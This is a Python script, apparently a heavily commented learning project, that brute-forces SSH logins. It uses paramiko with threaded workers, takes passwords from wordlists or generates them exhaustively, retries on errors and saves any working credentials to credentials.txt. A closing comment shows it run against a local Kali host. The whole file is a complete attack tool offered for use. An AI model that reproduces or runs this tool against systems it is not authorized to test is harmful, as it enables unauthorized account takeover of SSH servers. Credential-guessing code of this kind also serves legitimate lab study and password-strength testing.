import paramiko
import socket
import time
from colorama import init, Fore
import itertools
import string
import argparse
from threading import Thread
import queue
# Imports the sys module, which provides access to some variables used or maintained by the Python interpreter and to functions that interact strongly with the interpreter.
import sys
# Imports the contextlib module, which provides utilities for working with context managers and the with statement.
import contextlib
# Imports the os module, which provides a way to interact with the operating system
import os

init()
GREEN = Fore.GREEN
BLUE = Fore.BLUE
RESET = Fore.RESET
RED = Fore.RED

# Creates an instance of a queue. This queue will hold the username and password combinations that need to be tested against the SSH server.
q = queue.Queue()

# Decorator to define a context manager using a generator function.
@contextlib.contextmanager
# Defines a context manager to suppress standard error output.
def suppress_stderr():
    # Opens a null device to discard output.
    with open(os.devnull, "w") as devnull:
        # Saves the current standard error.
        old_stderr = sys.stderr
        # Redirects standard error to the null device.
        sys.stderr = devnull
        try:
            # Temporarily exits the context manager, allowing the body of the with statement to execute.
            yield
        finally:
            # Restores the original standard error.
            sys.stderr = old_stderr

# Defines a function to check if an SSH connection can be established with the given hostname, username, and password.
def is_ssh_open(hostname, username, password, retry_count=3, retry_delay=10):
    # Creates a new SSH client.
    client = paramiko.SSHClient()
    # Automatically adds the host key for the SSH server if it is missing.
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        with suppress_stderr():
            #Attempts to connect to the SSH server with the provided credentials and a timeout of 3 seconds.
            client.connect(hostname=hostname, username=username, password=password, timeout=3)
    # Catches a socket timeout exception.
    except socket.timeout:
        # Prints an error message in red indicating that the host is unreachable.
        print(f"{RED}[-] Host: {hostname} is unreachable. Time out. {RESET}")
        # Returns False to indicate that the connection attempt failed.
        return False
    except paramiko.AuthenticationException:
        # Prints an error message indicating that the provided credentials are invalid.
        print(f"[-] Invalid credentials for {username}:{password}")
    except paramiko.SSHException as e:
        # Checks if the retry count is greater than 0.
        if retry_count > 0:
            
            # Prints a message in blue indicating that the script will retry after a delay.
            print(f"{BLUE}[*] SSH Exception: {str(e)}{RESET}")
            # Prints a message indicating that the script will retry after a delay.
            print(f"{BLUE}[*] Retrying in {retry_delay} seconds...{RESET}")
            # Pauses execution for 60 seconds before retrying.
            time.sleep(retry_delay)
            # Recursively calls the function to retry the connection with decremented retry count and doubled delay.
            return is_ssh_open(hostname, username, password, retry_count-1, retry_delay * 2)
        # If the retry count is 0.
        else:
            # Prints a message indicating that the maximum retries have been reached.
            print(f"{RED}[!] Maximum retries reached. Skipping {username}:{password}{RESET}")
            # Returns False to indicate that the maximum retries have been reached.
            return False
    # Catches any other exceptions that occur.
    except Exception as e:
        # Prints an unexpected error message in red.
        print(f"{RED}[!] Unexpected error: {str(e)}{RESET}")
        # Returns False to indicate that an unexpected error occurred.
        return False
    else:
        # Prints a success message in green indicating that valid credentials were found.
        print(f"{GREEN} Found combo: \n\tHOSTNAME: {hostname}\n\tUSERNAME: {username}\n\tPASSWORD: {password}{RESET}")
        #  Returns True to indicate that the connection attempt was successful.
        return True

# Defines a function that loads lines from a specified file.
def load_lines(file_path):
    # Opens the specified file in read mode.
    with open(file_path, "r") as file:
        #  Reads all lines from the file and splits them into a list.
        lines = file.read().splitlines()
    # Returns the list of lines.
    return lines

# Defines a generator function that yields passwords of varying lengths.
def generate_passwords(min_length, max_length, chars):
    # Loops through each length from min_length to max_length.
    for length in range(min_length, max_length + 1):
        # Generates all possible combinations of the given characters for the current length.
        for passwords in itertools.product(chars, repeat=length):
            # Yields each generated password as a string
            yield ''.join(passwords)

# Defines a function that will be executed by each thread to process username-password pairs from the queue.
def worker(host):
    # Loops while the queue is not empty.
    while not q.empty():
        # Retrieves a username-password pair from the queue.
        username, password = q.get()
        # Checks if the SSH connection is successful with the current username and password.
        if is_ssh_open(host, username, password):
            # Opens a file named credentials.txt in write mode.
            with open("credentials.txt", "w") as f:
                # Writes the valid credentials to the file.
                f.write(f"{username}@{host}:{password}")
            # Clears the queue to stop other threads from processing.
            q.queue.clear()
            # Breaks out of the loop once valid credentials are found.
            break
        # Indicates that the current task (username-password attempt) is complete
        q.task_done()

# Defines the main function for parsing command-line arguments and managing the SSH brute force attack.
def main():
    parser = argparse.ArgumentParser(description="SSH Bruteforce.")
    parser.add_argument("host", help="Hostname or IP address of ssh server.")
    parser.add_argument("-P", "--passlist", help="Passwords list to brute force ssh.")
    parser.add_argument("-u", "--user", help="Single username to use.")
    # Adds an optional argument for a file containing a list of usernames rather than a single username like above
    parser.add_argument("-U", "--userlist", help="Usernames list to bruteforce ssh.")
    parser.add_argument("-g", "--generate", action="store_true", help="Generate passwords on the fly.")
    parser.add_argument("--min_length", type=int, help="The minimum length to generate passwords.")
    parser.add_argument("--max_length", type=int, help="The maximum length to generate passwords.")
    parser.add_argument("-c", "--chars", type=str, help="Characters to use for password generation")
    parser.add_argument("-t", "--threads", type=int, help="Number of threads to use.", default=4)

    args = parser.parse_args()
    # Assigns the parsed hostname or IP address to host.
    host = args.host
    # Assigns the parsed number of threads to threads.
    threads = args.threads
    # Checks if neither a single username nor a userlist is provided.
    if not args.user and not args.userlist:
        print("Please provide a single username or a usernames file.")
        # Exits the script with an error code.
        sys.exit() 
    # Checks if a userlist file is provided.
    if args.userlist:
        # Loads the usernames from the file.
        users = load_lines(args.userlist)
    # If a single username is provided.
    else:
        # Uses the single username.
        users = [args.user]
    # Checks if a password list file is provided.
    if args.passlist:
        # Loads the passwords from the file.
        passwords = load_lines(args.passlist)
    # If password generation is specified.
    elif args.generate:
        # Generates passwords on the fly
        passwords = generate_passwords(args.min_length, args.max_length, args.chars)
    #  If neither a password list nor password generation is specified.
    else:
        print("Please provide a password list or specify to generate passwords.")
        sys.exit(1)
    if args.passlist:
        # Prints the number of usernames to try.
        print(f"[+] Usernames to try: {len(users)}")
        # Prints the number of passwords to try.
        print(f"[+] Passwords to try: {len(passwords)}")
    else:
         # Prints the number of usernames to try.
        print(f"[+] Usernames to try: {len(users)}")
        # Prints the number of passwords to try.
        print(f"[+] Generating passwords on the fly.")
    
    # Iterates over the list of usernames.
    for user in users:
        # Iterates over the list of passwords.
        for password in passwords:
            # Puts the username-password pair into the queue
            q.put((user,password))

    # Creates the specified number of threads.
    for _ in range(threads):
        # Creates a new thread to execute the worker function.
        thread = Thread(target=worker, args=(host,))
        # Sets the thread as a daemon thread, meaning it will terminate when the main program exits.
        thread.daemon = True
        thread.start()
    
    q.join()

if __name__ == "__main__":
    main()


# to run this code, open terminal, set up kali linux by doing sudo systemctl start ssh and running for example:
# python3 .\advanced_ssh_brute.py 192.168.0.64 -g -c 1234567890 --min_length 4 --max_length 4 -U usernames.txt -t 2
# This program works only in certain cases, SSH server must be configured properly so this program can be used dynamically
